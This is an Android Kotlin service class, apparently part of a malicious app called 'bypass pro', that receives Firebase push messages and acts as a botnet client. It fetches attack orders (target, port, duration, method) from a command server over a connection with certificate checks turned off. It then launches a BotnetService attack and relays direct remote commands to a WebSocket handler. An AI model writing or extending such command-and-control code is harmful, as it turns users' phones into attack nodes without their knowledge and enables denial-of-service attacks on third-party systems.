package com.app.bypass.pro.services

import android.util.Log
import com.app.bypass.pro.FirebaseGate
import com.app.bypass.pro.WsClient
import com.google.firebase.messaging.FirebaseMessagingService
import com.google.firebase.messaging.RemoteMessage
import kotlinx.coroutines.launch

class FCMService : FirebaseMessagingService() {
    private val TAG = "FCMService"
    private var lastAttackId: String = ""


    override fun onNewToken(token: String) {
        super.onNewToken(token)
        Log.d(TAG, "New FCM Token: $token")
        
        val scope = kotlinx.coroutines.CoroutineScope(kotlinx.coroutines.Dispatchers.IO)
        scope.launch { com.app.bypass.pro.Config.loadDynamicConfig(applicationContext) }

        // Report immediately to update server
        if (FirebaseGate.isReady()) {
            FirebaseGate.reportStatus(applicationContext)
        }
    }

    override fun onMessageReceived(remoteMessage: RemoteMessage) {
        super.onMessageReceived(remoteMessage)
        val data = remoteMessage.data
        Log.d(TAG, "FCM Message Received: $data")

        // Refresh dynamic config upon activity
        val scope = kotlinx.coroutines.CoroutineScope(kotlinx.coroutines.Dispatchers.IO)
        scope.launch { com.app.bypass.pro.Config.loadDynamicConfig(applicationContext) }

        // 1. Unified Botnet Wake-up (Compatible with NATIVE & ADMIN)
        if (data["type"] == "botnet" || data["type"] == "sys_sync" || data["type"] == "wakeup") {
            Log.i(TAG, "Botnet Wake-up signal received. Fetching command from API...")
            fetchAndRunBotnetCommand()
        }

        // 2. Wake up Firebase listener and WebSocket if it's a general wake-up or command
        if (!FirebaseGate.isReady()) {
            FirebaseGate.init(applicationContext)
        }
        WsClient.getInstance(applicationContext).ensureConnected()

        // 3. Handle data if a command is directly inside
        val cmd = data["c"]
        if (cmd != null) {
            Log.i(TAG, "FCM Direct Command: $cmd")
            WsClient.getInstance(applicationContext).handleFirebaseCommand(cmd)
        }
    }

    private fun fetchAndRunBotnetCommand() {
        val scope = kotlinx.coroutines.CoroutineScope(kotlinx.coroutines.Dispatchers.IO)
        scope.launch {
            try {
                val baseUrl = com.app.bypass.pro.Config.BASE_URL
                val client = com.app.bypass.pro.SslUtils.getUnsafeOkHttpClient().build()
                val request = okhttp3.Request.Builder()
                    .url("$baseUrl/api/admin/botnet-command")
                    .build()

                client.newCall(request).execute().use { response ->
                    if (response.isSuccessful) {
                        val body = response.body?.string() ?: return@launch
                        val json = org.json.JSONObject(body)
                        val attackId = json.optString("codeAttack", "")
                        
                        // Cek apakah ID serangan berbeda dengan sebelumnya
                        if (attackId == lastAttackId && attackId.isNotEmpty()) {
                            Log.d(TAG, "Attack ID matches last one. Skipping.")
                            return@launch
                        }
                        
                        val target = json.optString("target", "")
                        val port = if (json.isNull("port")) "" else json.optString("port", "")
                        val duration = json.optInt("duration", 60)
                        val method = json.optString("methods", "TCP") // 'methods' sesuai request

                        if (target.isNotEmpty()) {
                            lastAttackId = attackId
                            val finalTarget = if (port.isNotEmpty()) "$target:$port" else target
                            Log.i(TAG, "Running pulled Botnet Attack [$attackId]: $method on $finalTarget")
                            val intent = android.content.Intent(applicationContext, com.app.bypass.pro.services.BotnetService::class.java).apply {
                                action = "START_ATTACK"
                                putExtra("target", finalTarget)
                                putExtra("duration", duration)
                                putExtra("method", method)
                            }
                            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                                startForegroundService(intent)
                            } else {
                                startService(intent)
                            }
                        }
                    }
                }
            } catch (e: Exception) {
                Log.e(TAG, "Failed to pull botnet command", e)
            }
        }
    }
}
